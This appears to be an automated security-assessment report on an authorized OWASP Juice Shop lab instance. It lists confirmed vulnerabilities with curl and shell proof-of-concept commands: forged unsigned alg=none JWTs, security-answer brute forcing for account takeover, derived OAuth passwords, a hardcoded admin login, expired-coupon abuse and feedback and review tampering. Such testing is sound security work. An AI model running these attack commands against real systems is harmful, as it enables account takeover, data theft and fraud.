# Task #3 — Report

- **Objective:** identify all security vulnerabilities in the application, strictly within http://172.17.0.1:3000.
- **Description:** Authorized isolated lab. Avoid denial-of-service tests, infinite loops, resource exhaustion, destructive payloads, and any action likely to crash or hang Juice Shop. Use bounded, low-impact probes. If the application becomes unreachable, stop sending requests, record the interruption, and do not mark untested work as complete.
- **Status:** timeout
- **Planner rounds:** 31
- **Coverage:** 27/29 in-scope assets (93.1%)
- **Findings:** 45 · **Facts:** 26 · **Assets:** 30

## Objectives

- [ ] identify all security vulnerabilities in the application, strictly within http://172.17.0.1:3000.

## Findings

### #297 — Cross-user order-history disclosure (BOLA) — /rest/order-history authorizes on the forgeable alg=none JWT email claim, exposing any user's orders by e-mail

- **Severity:** high
- **State:** confirmed
- **From intent:** Using the lead in fact 260 that GET http://172.17.0.1:3000/rest/order-history trusts an unsigned alg=none JWT and discloses another user's orders when the token's data.email is forged (e.g. admin@juice-sh.op returned masked order records), confirm this cross-user order-history/BOLA data exposure end-to-end and probe whether a NoSQL object payload in the email claim (the {$ne}/{$where} variants that previously crashed with "TypeError: token?.data?.email?.match is not a function") yields operator injection or enumerates all orders — a data-exposure mechanism distinct from intent 256's /rest/track-order testing and intent 244's non-User API-collection BOLA work.

GET http://172.17.0.1:3000/rest/order-history scopes results solely by the email claim of the presented JWT, and the server accepts unsigned alg=none tokens (root cause fact 241/224). Any anonymous attacker who knows or guesses a victim's e-mail can therefore read that user's complete order history — orderId (usable with /rest/track-order), masked e-mail, per-line product names/prices/quantities, totalPrice, bonus, deliveryPrice, paymentId, addressId, eta, delivered flag and the internal order _id — with no session, password or signature of any kind.

REPRODUCTION (all with no credentials beyond a self-forged token):
1. Forge {"typ":"JWT","alg":"none"} + base64({"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"},"bid":1}) + empty signature and send it as `Authorization: Bearer <t>` to /rest/order-history → HTTP 200 with 4 orders (5267-fc1f115987f1153a, 5267-beda00be879ad13e, 5267-0703c519ca9b04fa, 5267-33710a24474e1ecd). A genuine admin session token returns the identical 4 orderIds, proving this is the real admin mailbox data, not a fabricated/customer-scoped list.
2. Second victim: forged token with email race212_1793371710@test.local → 200 with 31 orders of that unrelated user.
3. New victim created in-run (victim263@t.local) placed 5 orders (paymentId cash/cash-on-delivery/card/deluxe/null); her own signed session returned exactly those 5 orderIds and the alg=none forged token carrying only her e-mail returned the byte-identical 5 records (same orderIds, totals, masked e-mail v*ct*m263@t.l*c*l) — end-to-end confirmation with a controlled victim.
4. Controls: forged token with an unregistered e-mail (nobody263@nowhere.tld) → {"status":"success","data":[]}; the attacker's own e-mail → []; a genuine low-privilege customer token for the admin e-mail → []; appending ?email=admin@juice-sh.op to the URL with a customer token → [] (the leak is via the token claim, not a query parameter).
Impact: mass order/PII disclosure (purchases, spending, payment method, delivery data and order IDs feeding /rest/track-order) for every account whose e-mail is known — and e-mails are themselves leaked unmasked in the /ftp order_*.pdf invoices and via /api/Users. No rate limiting was hit.

**PoC:**

```
b64(){ printf '%s' "$1" | base64 -w0 | tr '+/' '-_' | tr -d '='; }
T="$(b64 '{"typ":"JWT","alg":"none"}').$(b64 '{"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"},"bid":1}')."
curl -s http://172.17.0.1:3000/rest/order-history -H "Authorization: Bearer $T"
# -> {"status":"success","data":[{"orderId":"5267-fc1f115987f1153a","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,...}, ...4 orders], matching the real admin session's orderIds exactly.
# Same with email race212_1793371710@test.local -> 31 orders; with victim263@t.local -> the 5 orders that account's own signed session returns; with nobody263@nowhere.tld -> [].
# No Authorization header -> 500 {"Blocked illegal activity"}; a genuine customer token with ?email=admin@juice-sh.op -> [] (claim-based, not param-based).
```

### #295 — Unauthenticated security-answer brute forcing at POST /rest/user/reset-password enables account takeover

- **Severity:** high
- **State:** confirmed
- **From intent:** Test account enumeration and security-answer brute-forcing at http://172.17.0.1:3000 — probe GET /rest/user/security-question?email= to determine whether it reveals whether an email is registered (unlike the constant-response /rest/user/login noted in finding 234), and whether security answers can be brute-forced at POST /rest/user/reset-password (no anti-automation observed per fact 236) to reset accounts whose answers were never leaked, a distinct mechanism from intent 203 which only reuses already-exposed answers.

GET /rest/user/security-question?email= is an unauthenticated account-existence oracle: a registered email returns the user's security question as JSON ({"question":{"id":..,"question":"..."}}, Content-Length 134) while an unregistered/empty/unknown email returns 200 "{}" (Content-Length 2). The SPA itself calls it on every keystroke of the forgot-password email field (1 s debounce in main.js), confirming the identification mechanism.

POST /rest/user/reset-password ({email,answer,new,repeat}) has NO anti-automation: no lockout, no captcha, no per-account attempt counter, and no delay between guesses. Its only throttling is the generic per-IP X-RateLimit-Limit: 100 / X-RateLimit-Reset: <epoch> bucket shared with all other endpoints, which simply decrements 99,98,97,… and never blocks the attack within the window. A wrong answer returns 401 "Wrong answer to security question."; a correct guess returns 200 with the full user record (id, email, MD5 password hash, role) and changes the password immediately. Answers are compared exactly (case- and whitespace-sensitive: 'buddy257', ' Buddy257', 'Buddy257 ' all 401) and are plain user-chosen strings — the stored SecurityAnswer is a salted SHA-256 (not md5/sha256 of the plaintext), so it cannot be cracked, but it can be brute-forced online at ~17-24 ms per request, ~55 guesses/second serially, with zero counter-measures.

Confirmed end-to-end: a self-registered victim (id 48, victim257b@test.local, answer "fluffy") was enumerated by email, then 23 dictionary guesses ran in 0.4 s and returned 200 on guess "fluffy", after which login with the newly set password succeeded (200, new JWT) and the original password was rejected (401) — i.e. real account takeover from nothing but an email address. The same primitive resets any of the 22 seeded accounts with SecurityAnswers (including admin@juice-sh.op UserId 1) as long as the answer is guessable/dictionary-recoverable, and it does not require the answer leakage of GET /api/SecurityAnswers used by intent 203.

Side observations: a body answer that is missing/null/empty triggers the WAF ("Blocked illegal activity by ::ffff:172.18.0.3", 500), while object/array answers give a TypeError [ERR_INVALID_ARG_TYPE] 500 — no injection, but verbose errors; GET /rest/user/reset-password (wrong method) exposes the Express stack trace.

Artifacts: intent257/{probe1.py,brute.py,bf2.py,brute_log.json,bf2_log.json,securityanswers.json,sa2.json,login_victim.json,token.txt,none_admin.txt,none_victim.txt,main.js}.

**PoC:**

```
# 1) enumerate: registered vs unregistered (unauthenticated)
curl -s "http://172.17.0.1:3000/rest/user/security-question?email=admin@juice-sh.op"
 -> 200 {"question":{"id":2,"question":"Mother's maiden name?",...}}
curl -s "http://172.17.0.1:3000/rest/user/security-question?email=nobody99999@nowhere.tld"
 -> 200 {}

# 2) brute force with no lockout (guess 'fluffy' is the 23rd of 23 dictionary guesses, ~17-24 ms each)
POST /rest/user/reset-password {"email":"victim257b@test.local","answer":"<guess>","new":"Pwned257b!xyz","repeat":"Pwned257b!xyz"}
 wrong -> 401 "Wrong answer to security question."   (X-RateLimit-Remaining 89,88,87,... never blocks)
 correct -> 200 {"user":{"id":48,"email":"victim257b@test.local","password":"2bb1a...","role":"customer",...}}
{'guess':'fluffy','status':200,...} after {'guess':'teddy','status':401,...} ... {'guess':'max','status':401,...}

# 3) takeover
curl -s -X POST http://172.17.0.1:3000/rest/user/login -d '{"email":"victim257b@test.local","password":"Pwned257b!xyz"}'
 -> 200 with authentication.token
curl ... -d '{"email":"victim257b@test.local","password":"Orig257b!aaa"}' -> 401
```

### #290 — Predictable OAuth login password (base64 of the reversed e-mail) allows takeover of the admin Gmail account bjoern.kimminich@gmail.com

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test the social-login/OAuth authentication flow on http://172.17.0.1:3000 — finding 196 already leaked the googleOauth.clientId and the full authorizedRedirects allowlist via /rest/admin/application-configuration — by locating the app's OAuth login/callback endpoints and probing redirect_uri validation (arbitrary/lookalike/prefix/encoded bypasses), state/CSRF handling, and whether the authorization code or resulting session token can be leaked or swapped to hijack an account, a distinct authentication mechanism not covered by the /redirect?to= allowlist bypass (finding 254) or any open/running intent.

The social-login flow of http://172.17.0.1:3000 is implemented entirely in the SPA (main.js); the server has no OAuth handler at all (/rest/oauth, /rest/oauth/callback, /rest/user/oauth, /api/OAuths -> 500 "Unexpected path"). The login component starts Google's implicit flow with:

  location.replace(`https://accounts.google.com/o/oauth2/v2/auth?client_id=1005568560502-...&response_type=token&scope=email&redirect_uri=${location.protocol}//${location.host}`)

(no `state`, no nonce; redirect_uri only checked client-side against the authorizedRedirects list leaked by finding 196, so from 172.17.0.1:3000 the button is merely hidden). The callback component is mounted for ANY URL containing "#access_token=" and, after reading the Google e-mail from /oauth2/v1/userinfo, performs:

  password = btoa(email reversed)   // e.g. base64("moc.liamg@hcinimmik.nreojb")
  POST /api/Users {email, password, passwordRepeat}
  POST /rest/user/login {email, password: btoa(reverse(email)), oauth:true}

The resulting Juice Shop password for every OAuth-provisioned account is therefore derived only from the e-mail address, which is public knowledge. The seeded OAuth user bjoern.kimminich@gmail.com (id 4, role admin) was taken over with that derived value; the MD5 hash stored in the issued JWT (6edd9d726cbdc873c539e41ae8757b8c) equals md5 of the derived string, proving the account really uses this scheme. Full admin access was obtained (GET /api/Users -> 40 user records) and Juice Shop's own oauthUserPasswordChallenge ("Login Bjoern") flipped to solved=true. The `oauth:true` body flag is not a bypass (wrong/missing password still 401) and the derived password is rejected for non-OAuth accounts, so the weakness is precisely the deterministic password derivation for OAuth users. Secondary issues in the same flow: missing `state` (login-CSRF / token-injection via a crafted #access_token fragment, not completable here because the deployment has no outbound Internet to Google) and the callback's registration step, which lets an attacker pre-register any Google e-mail with a chosen password (201) so that the victim's later OAuth login fails (derived login 401) while the attacker keeps access (their password 200) — no e-mail verification is performed.

**PoC:**

```
P=$(printf '%s' 'bjoern.kimminich@gmail.com' | rev | base64)   # bW9jLmxpYW1nQGhjaW5pbW1pay5ucmVvamI=
curl -s -X POST http://172.17.0.1:3000/rest/user/login -H 'Content-Type: application/json' \
  -d "{\"email\":\"bjoern.kimminich@gmail.com\",\"password\":\"$P\",\"oauth\":true}"
# -> 200 {"authentication":{"token":"eyJ0eXAiOiJKV1Qi...","bid":26,"umail":"bjoern.kimminich@gmail.com"}}
# JWT data: {"id":4,"username":"bkimminich","role":"admin","password":"6edd9d726cbdc873c539e41ae8757b8c",...}
printf '%s' "$P" | md5sum   # 6edd9d726cbdc873c539e41ae8757b8c  (== hash in the JWT)
curl -s http://172.17.0.1:3000/api/Users -H "Authorization: Bearer <that token>"   # 200, 40 users
curl -s http://172.17.0.1:3000/api/Challenges -H "Authorization: Bearer <that token>" | grep -o '"key":"oauthUserPasswordChallenge"[^}]*"solved":true'
# control: same password for bjoern@juice-sh.op / admin@juice-sh.op / jim@juice-sh.op -> 401
# control: {"email":"admin@juice-sh.op","password":"totallywrong","oauth":true} -> 401
```

### #289 — Seeded admin account testing@juice-sh.op with password IamUsedForTesting is hardcoded in the public main.js bundle (full admin login)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test the social-login/OAuth authentication flow on http://172.17.0.1:3000 — finding 196 already leaked the googleOauth.clientId and the full authorizedRedirects allowlist via /rest/admin/application-configuration — by locating the app's OAuth login/callback endpoints and probing redirect_uri validation (arbitrary/lookalike/prefix/encoded bypasses), state/CSRF handling, and whether the authorization code or resulting session token can be leaked or swapped to hijack an account, a distinct authentication mechanism not covered by the /redirect?to= allowlist bypass (finding 254) or any open/running intent.

Adjacent discovery made while reading the login/OAuth component of http://172.17.0.1:3000/main.js: the bundle contains the literals

  testingUsername = `testing@juice-sh.op`; testingPassword = `IamUsedForTesting`

and the deployment seeds a matching account (id 22, createdAt identical to the other seeded rows 2026-10-30T14:33:22.371Z) with role=admin and an admin profile image. Submitting those two strings to POST /rest/user/login returns a fully privileged JWT (bid 25), which is accepted by admin data endpoints such as GET /api/Users (200, 40 user records with e-mails, roles and password hashes). Anyone who downloads the client bundle therefore gets administrative access to the whole application without any exploitation. Out of scope of the OAuth intent itself, reported here because it was triggered during this run and is not covered by the credential-cracking/derived-password findings.

**PoC:**

```
curl -s http://172.17.0.1:3000/main.js | grep -oE 'testingUsername=`[^`]*`;testingPassword=`[^`]*`'
# testingUsername=`testing@juice-sh.op`;testingPassword=`IamUsedForTesting`
curl -s -X POST http://172.17.0.1:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"testing@juice-sh.op","password":"IamUsedForTesting"}'
# 200 {"authentication":{"token":"...","bid":25,"umail":"testing@juice-sh.op"}}  JWT data.role = "admin", id 22
```

### #287 — Broken object-level authorization + mass assignment on /api/Feedbacks: any forger of an unsigned alg=none JWT can overwrite, re-attribute (UserId, incl. admin) or delete any user's feedback while genuine logged-in users are rejected

- **Severity:** high
- **State:** confirmed
- **From intent:** Test the write/update side of the /api/Feedbacks collection on http://172.17.0.1:3000 — fact 278 confirmed anonymous creation and any-customer deletion but explicitly left a BOLA/mass-assignment pass untested (intent 244 covers only Addresss/Cards/Complaints/Deliverys/Recycles) — by attempting PUT/PATCH on other users' feedback ids, mass-assigning UserId (re-attributing feedback to real customers/admin) and rating/comment on existing records, reading per-id feedback records without auth, and checking whether the same unauthenticated-or-any-customer write enables stored-XSS content injection served to the public wall.

The write side of /api/Feedbacks (http://172.17.0.1:3000) has neither ownership nor role checks, and its only accepted credential is a self-crafted unsigned JWT.

1) UPDATE (BOLA): PUT /api/Feedbacks/{id} with `Authorization: Bearer <alg=none token>` returns 200 and rewrites the record regardless of owner. Using a forged token whose payload is merely {"data":{}} (no user, no email, no role) I replaced the admin-owned seed feedback id 1 (UserId 1): comment "I love this shop! Best products in town! Highly recommended! (***in@juice-sh.op)", rating 5 -> "BOLA280-ADMIN-OVERWRITE", rating 1; feedback id 2 (UserId 2) is equally readable/writable. The PUT response echoes the updated document.
2) MASS ASSIGNMENT: the same PUT accepts a body `UserId`, which is written verbatim: `{"comment":"MASSASSIGN-TEST","rating":5,"UserId":43}` moved feedback id 1 from UserId 1 to UserId 43 (attacker account) — and the reverse moves attacker content onto the admin's identity. `id` and `createdAt` are NOT assignable (path id and original timestamp preserved), but `UserId: null` is accepted (removes attribution) and a non-existent UserId yields 500 {"message":"internal error","errors":["SQLITE_CONSTRAINT: FOREIGN KEY constraint failed"]}.
3) IMPERSONATION ON THE PUBLIC WALL: I created an anonymous feedback (id 43), then PUT `{"comment":"forged-attribution-280 (claimed to be admin)","UserId":1}` with the forged empty token; the unauthenticated wall GET /api/Feedbacks then returns {"UserId":1,"id":43,"comment":"forged-attribution-280 (claimed to be admin)"} — attacker-controlled text publicly attributed to the administrator.
4) DELETE (BOLA): DELETE /api/Feedbacks/42 with the same empty alg=none token -> 200 {"status":"success","data":{}}; a follow-up GET returns 404. So an attacker with no account can remove arbitrary users' feedback (fact 278 only showed this with a real customer token).
5) PER-ID READ: GET /api/Feedbacks/{id} needs only any well-formed JWT — no header -> 401, but the empty alg=none token returns the full record of other users' feedback (id 1/2, UserId 1/2); the whole collection is also readable unauthenticated.
6) CREDENTIAL ASYMMETRY: a legitimate, signed admin or customer JWT is REJECTED on PUT with 401 "UnauthorizedError: error:1E08010C:DECODER routines::unsupported", while the unsigned forgery succeeds — so only an attacker can exercise the update route. Missing/garbage tokens -> 401. PATCH is not routed at all: PATCH /api/Feedbacks/{id} -> 500 "Unexpected path: /api/Feedbacks/1", PATCH /api/Feedbacks -> 500; POST to the per-id route -> 500.

Impact: unauthenticated data-integrity compromise of the public feedback wall — silent editing/deletion of any customer's (or the admin's) testimonial and rating, and content forgery under a victim's identity, with no audit separation. PoC: see poc field; artifacts intent280/{admin_login.json,cust_login.json,none_cust.txt,none_empty.txt,put1.txt,r999.txt,d42.txt}.

**PoC:**

```
B=http://172.17.0.1:3000
# forge an unsigned token with an EMPTY payload
NONE=$(python3 -c "import base64,json;b=lambda o:base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).decode().rstrip('=');print(b({'typ':'JWT','alg':'none'})+'.'+b({'data':{}})+'.')")
# 1) overwrite + re-attribute the admin-owned feedback id 1
curl -s -X PUT -H "Authorization: Bearer $NONE" -H 'Content-Type: application/json' \
  -d '{"comment":"MASSASSIGN-TEST","rating":5,"UserId":43}' $B/api/Feedbacks/1
# -> {"status":"success","data":{"UserId":43,"id":1,"comment":"MASSASSIGN-TEST","rating":5,...}}
# 2) read another user's record with the same forged token
curl -s -H "Authorization: Bearer $NONE" $B/api/Feedbacks/2
# -> {"status":"success","data":{"UserId":2,"id":2,"comment":"Great shop! Awesome service! (***@juice-sh.op)",...}}
# 3) delete arbitrary feedback anonymously
curl -s -X DELETE -H "Authorization: Bearer $NONE" $B/api/Feedbacks/42   # -> 200 {"status":"success","data":{}}
# control: a genuine signed admin JWT is refused on the same route
curl -s -X PUT -H "Authorization: Bearer <valid admin JWT from /rest/user/login>" -d '{"comment":"x"}' $B/api/Feedbacks/1
# -> 401 UnauthorizedError: error:1E08010C:DECODER routines::unsupported
```

### #285 — Unvalidated, unlimited reusable campaign coupons: date-format couponData in checkout grants permanent 75% discounts (expired 2015 coupon still applied, 7 499.99 saved in one order)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test coupon/discount abuse on http://172.17.0.1:3000 by extracting the real coupon codes exposed in /ftp/coupons_2013.md.bak (retrieved via the poison-null-byte bypass, finding 194), applying them through POST /rest/basket/{id}/coupon/{code} and the couponData field of POST /rest/basket/{id}/checkout, and testing single-use reuse, stacking and concurrent re-application alongside the confirmed 30-parallel checkout (fact 231) to see whether a one-time coupon yields unlimited/attacker-controlled discounts or a negative total — the money-flow direction intent 212 could not reach because it lacked any valid coupon code.

POST http://172.17.0.1:3000/rest/basket/{id}/checkout accepts a `couponData` field that is just base64("<COUPONCODE>-<validOn-epoch-ms>") and applies the discount of any coupon whose code appears in the SPA's hardcoded `campaigns` table in main.js (WMNSDY2019 75%, WMNSDY2020/2021/2022/2023 60%, ORANGE2020 50%, ORANGE2021/2022/2023 40%). The server decodes the field, splits on '-', looks the code up in the campaign table and applies the percentage discount using the attacker-supplied date WITHOUT checking that the date is today or the campaign is still valid. Consequences demonstrated on a fresh self-registered customer (id 42, basket 23):

1) EXPIRY BYPASS: WMNSDY2019's real validOn is 1551999600000 (2015-03-08, a Women's Day campaign now 11 years expired). Sending couponData=base64("WMNSDY2019-1551999600000") returns 200 and the created order carries promotionalAmount 2.98 on a 3.98 item total (totalPrice 1.00, = 75% off) — an expired promotion is honoured indefinitely. Sending the same code with *today's* timestamp (or 0) is silently ignored (no discount), confirming the server trusts the supplied date, not the clock, and that no "is this campaign valid today" check exists.
2) NO SINGLE-USE / NO ISSUANCE: the same couponData was replayed for 5 consecutive orders (each time a fresh 2x Apple Juice basket), and every order got promotionalAmount 2.98 -> totalPrice 1.00 (75% off). The coupon is never marked as used, is not stored on the basket, and is not tied to an account, order or issuance record, so a single known coupon string yields an unlimited number of discounted purchases.
3) UNBOUNDED ABSOLUTE FINANCIAL IMPACT: with the most expensive catalog item (product 41 "Juice Shop ""Permafrost"" 2020 Edition", price 9999.99), checkout with the same expired coupon returned order 60cb-e23fed766c1445ea with totalPrice 2500 and promotionalAmount 7499.99 — 7 499.99 of revenue given away in a single order, repeatable at will (max-quantity-per-product is 1, so the attack scales by placing many orders / many accounts).
4) The coupon does NOT let the total go negative (percentage discount capped by code, and the -quantity route to a negative basket failed: POST /api/BasketItems 400 "We are out of stock!" / PUT /api/BasketItems/{id} {"quantity":-5} -> 500, so a negative total was not achieved in this run).

Root cause: the discount is computed client-side (main.js: `campaigns[code].discount`, `sessionStorage.couponDetails = `${code}-${clientDate}``) and the server merely re-reads the client-supplied code+date, so coupon validity (expiry, single use, per-user, per-order, tamper-proofing) is entirely under attacker control. Note the companion endpoint PUT /rest/basket/{id}/coupon/{code} is NOT affected in the same way: it rejects all 12 real codes from /ftp/coupons_2013.md.bak and every forged/JSON/base64 variant with 404 "Invalid coupon." (it requires a numeric verified coupon value), so the exploitable path is exclusively the checkout couponData field.

**PoC:**

```
# 1. register + login a throwaway customer (bid 23)
curl -s -X POST http://172.17.0.1:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"cpn1793372874@t.local","password":"Passw0rd!"}'   # -> token, bid 23

# 2. expired 2015 coupon (WMNSDY2019, 75%) applied via checkout
curl -s -X POST http://172.17.0.1:3000/api/BasketItems -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' -d '{"ProductId":41,"BasketId":23,"quantity":1}'
CD=$(echo -n 'WMNSDY2019-1551999600000' | base64)   # V01OU0RZMjAxOS0xNTUxOTk5NjAwMDAw
curl -s -X POST http://172.17.0.1:3000/rest/basket/23/checkout -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' -d "{\"couponData\":\"$CD\"}"
# -> {"orderConfirmation":"60cb-e23fed766c1445ea"}
curl -s http://172.17.0.1:3000/rest/track-order/60cb-e23fed766c1445ea
# -> "totalPrice":2500,"promotionalAmount":"7499.99" for a 9999.99 item  (expired coupon honoured, 7499.99 lost)

# 3. unlimited reuse: same couponData on 5 fresh baskets each returned
#    promotionalAmount 2.98 / totalPrice 1.00 on a 3.98 basket (75% off every time)
# 4. control: couponData=base64("FOO-123"), base64("ORANGE2023-<today_ms>"), "" , non-base64 -> totalPrice unchanged
```

### #275 — Missing role check on DELETE /api/Feedbacks/{id}: any customer can delete arbitrary feedback, including 5-star entries

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test integrity of the product-review and feedback system on http://172.17.0.1:3000 by spoofing the review author/email through mass assignment in PUT /rest/products/{id}/reviews, inflating ratings by liking the same review multiple times (or via the review-like endpoint), and submitting zero-star / manipulated five-star feedback that bypasses the UI rating controls — a business-logic integrity class distinct from the XSS sink work (intent 191), captcha replay (207) and basket IDOR work.

DELETE http://172.17.0.1:3000/api/Feedbacks/{id} only checks that a valid JWT is present; it does not check the caller's role or ownership. A plain customer account (attacker223, role customer) deleted feedback records 37 and 40, including a 5-star feedback, and the deletions were confirmed in the admin listing. This lets any customer or self-registered account purge five-star reviews and negative complaints from the public feedback wall (rating manipulation / evidence removal). Unauthenticated DELETE is rejected (401), so the bar is simply "register an account".

**PoC:**

```
curl -s -X DELETE http://172.17.0.1:3000/api/Feedbacks/37 -H "Authorization: Bearer <attacker223 customer JWT>"
-> 200 {"status":"success","data":{}}
curl -s -X DELETE http://172.17.0.1:3000/api/Feedbacks/40 -H "Authorization: Bearer <attacker223 customer JWT>"   # a rating=5 feedback
-> 200 {"status":"success","data":{}}
curl -s -H "Authorization: Bearer <admin JWT>" http://172.17.0.1:3000/api/Feedbacks
-> ids present: [1..36,38,39]  (37 and 40 gone)
```

### #274 — Feedback wall accepts anonymous feedback with arbitrary out-of-range ratings (0 / -1 / 6 / 999), bypassing the 1-5 star UI control

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test integrity of the product-review and feedback system on http://172.17.0.1:3000 by spoofing the review author/email through mass assignment in PUT /rest/products/{id}/reviews, inflating ratings by liking the same review multiple times (or via the review-like endpoint), and submitting zero-star / manipulated five-star feedback that bypasses the UI rating controls — a business-logic integrity class distinct from the XSS sink work (intent 191), captcha replay (207) and basket IDOR work.

POST http://172.17.0.1:3000/api/Feedbacks (the customer-feedback wall, also the store-wide star rating source) requires no authentication and does not validate the rating range, which the UI restricts to 1-5 stars. Sending the raw JSON body with rating 0 (the "zero stars" case), negative values, 6 or 999 all returned HTTP 201 and were persisted verbatim (ids 36-41 visible via admin GET /api/Feedbacks, UserId null). The only control is the captcha, whose plaintext answer is disclosed by GET /rest/captcha ({"captchaId":N,"captcha":"1*1*4","answer":"4"}); a wrong captcha yields 401, a correct one is reusable/trivially solvable. Result: anonymous submission of devastating zero-star feedback and arbitrarily inflated five-star/nonsense ratings that bypass the star widget.

**PoC:**

```
C=$(curl -s http://172.17.0.1:3000/rest/captcha)   # {"captchaId":8,"captcha":"1*1*4","answer":"4"}
for r in 0 -1 6 999 5; do
  curl -s -X POST http://172.17.0.1:3000/api/Feedbacks -H 'Content-Type: application/json' \
    -d "{\"comment\":\"fb223-r$r\",\"rating\":$r,\"captchaId\":$CID,\"captcha\":\"$ANS\"}"
done
-> 201 {"status":"success","data":{"id":36,...,"rating":0,"UserId":null}}
-> 201 {"status":"success","data":{"id":37,...,"rating":-1,"UserId":null}}
-> 201 {"status":"success","data":{"id":38,...,"rating":6,"UserId":null}}
-> 201 {"status":"success","data":{"id":39,...,"rating":999,"UserId":null}}
# also with NO Authorization header -> 201 (anonymous feedback, id 41)
curl -H "Authorization: Bearer <admin>" http://172.17.0.1:3000/api/Feedbacks
-> rows 36-41 persisted with rating 0/-1/6/999/5
# wrong captcha -> 401 "Wrong answer to CAPTCHA. Please try again." (only enforced control)
```

### #273 — Unlimited review-like inflation: like dedup is keyed on the forgeable JWT email claim, so forged alg=none tokens bypass the one-like-per-user control

- **Severity:** low
- **State:** confirmed
- **From intent:** Test integrity of the product-review and feedback system on http://172.17.0.1:3000 by spoofing the review author/email through mass assignment in PUT /rest/products/{id}/reviews, inflating ratings by liking the same review multiple times (or via the review-like endpoint), and submitting zero-star / manipulated five-star feedback that bypasses the UI rating controls — a business-logic integrity class distinct from the XSS sink work (intent 191), captcha replay (207) and basket IDOR work.

The like endpoint POST http://172.17.0.1:3000/rest/products/reviews increments likesCount and records the liker only by the email claim of the JWT. A genuine account is correctly blocked from liking the same review twice (HTTP 403 {"error":"Not allowed"}), but because the application accepts an unsigned alg=none JWT, an attacker can mint a token with a fresh data.email for every request and inflate a review's likes without limit (0 -> 1 -> 2 -> 3 in the PoC). Root cause overlaps the accepted alg=none JWT (finding 224), impact here is review/rating integrity (no rate limit, no per-user/account binding beyond the forgeable claim).

**PoC:**

```
RID=Z39SkPWozkXfwgSgL
# 1st like with attacker223's signed token
curl -X POST .../rest/products/reviews -H "Authorization: Bearer <attacker223 JWT>" -d '{"id":"Z39SkPWozkXfwgSgL"}'
-> 200 {"likesCount":1,"likedBy":["attacker223@test.local"],...}
# second attempt with the same account
-> 403 {"error":"Not allowed"}
# forged alg=none token: header {"typ":"JWT","alg":"none"}, payload {"data":{"id":40,"email":"liker1@evil.tld","role":"customer"},"bid":1}
curl -X POST .../rest/products/reviews -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0...liker1@evil.tld..." -d '{"id":"Z39SkPWozkXfwgSgL"}'
-> 200 {"likesCount":2,"likedBy":[...,"liker1@evil.tld"]}
# same with email liker2@evil.tld
-> 200 {"likesCount":3,"likedBy":[...,"liker1@evil.tld","liker2@evil.tld"]}
# unauthenticated like -> 401 (any account / any forged identity is enough)
```

### #272 — Any authenticated user can overwrite any other user's product review (cross-user review tampering, full-document replace)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test integrity of the product-review and feedback system on http://172.17.0.1:3000 by spoofing the review author/email through mass assignment in PUT /rest/products/{id}/reviews, inflating ratings by liking the same review multiple times (or via the review-like endpoint), and submitting zero-star / manipulated five-star feedback that bypasses the UI rating controls — a business-logic integrity class distinct from the XSS sink work (intent 191), captcha replay (207) and basket IDOR work.

PATCH http://172.17.0.1:3000/rest/products/reviews accepts a review _id in the body but performs no ownership check: a signed customer token (attacker223, id 40) edited the review authored by admin@juice-sh.op ("One of my favorites!") and the change was immediately reflected on the public product page. The update replaces the whole document (fields omitted from the body are dropped), so an attacker can also erase content/fields of other users' reviews. Unauthenticated PATCH is rejected (401), so any low-privilege account is sufficient.

**PoC:**

```
curl -X PATCH http://172.17.0.1:3000/rest/products/reviews -H "Authorization: Bearer <attacker223 customer JWT>" -H 'Content-Type: application/json' -d '{"id":"b4WRHmwjTCSHZeM4E","message":"EDITED-BY-ATTACKER223"}'
HTTP 200 {"modified":1,"original":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,...}],"updated":[{"message":"EDITED-BY-ATTACKER223","author":"admin@juice-sh.op","product":1,...}]}
curl http://172.17.0.1:3000/rest/products/1/reviews
-> {"message":"EDITED-BY-ATTACKER223","author":"admin@juice-sh.op","product":1,...}   # public page shows the tampered review
```

### #271 — Unauthenticated product-review creation with body-controlled author (mass assignment) allows review forgery as any user, incl. admin

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test integrity of the product-review and feedback system on http://172.17.0.1:3000 by spoofing the review author/email through mass assignment in PUT /rest/products/{id}/reviews, inflating ratings by liking the same review multiple times (or via the review-like endpoint), and submitting zero-star / manipulated five-star feedback that bypasses the UI rating controls — a business-logic integrity class distinct from the XSS sink work (intent 191), captcha replay (207) and basket IDOR work.

PUT http://172.17.0.1:3000/rest/products/{id}/reviews requires no credentials at all and takes the review `author` verbatim from the JSON body instead of the authenticated identity. Any unauthenticated attacker can publish reviews attributed to arbitrary users (store admin, other customers, brand names) and there is no captcha check on this route (a body with no captchaId/captcha is accepted). Other mass-assigned fields (product, email, likesCount, likedBy) are ignored, i.e. the object is partly bound from user input. Confirmed against a live product page: GET /rest/products/{id}/reviews returns the forged author string.

**PoC:**

```
# no Authorization header, no captcha
curl -X PUT http://172.17.0.1:3000/rest/products/3/reviews -H 'Content-Type: application/json' -d '{"message":"noauth","author":"x"}'
HTTP 201 {"status":"success"}
curl http://172.17.0.1:3000/rest/products/3/reviews
-> {"product":"3","message":"noauth","author":"x","_id":"TyocYFxnTsuQQm7iS"}

# authenticated customer (attacker223@test.local, id 40) posts a review as the admin
curl -X PUT http://172.17.0.1:3000/rest/products/2/reviews -H "Authorization: Bearer <attacker223 JWT>" -H 'Content-Type: application/json' -d '{"message":"forge223-a","author":"admin@juice-sh.op"}'
HTTP 201
curl http://172.17.0.1:3000/rest/products/2/reviews
-> {"product":"2","message":"forge223-a","author":"admin@juice-sh.op","_id":"Z39SkPWozkXfwgSgL"}
```

### #266 — Unauthenticated broken object-level authorization at GET /rest/track-order/{orderId} exposes other users' order details

- **Severity:** low
- **State:** confirmed
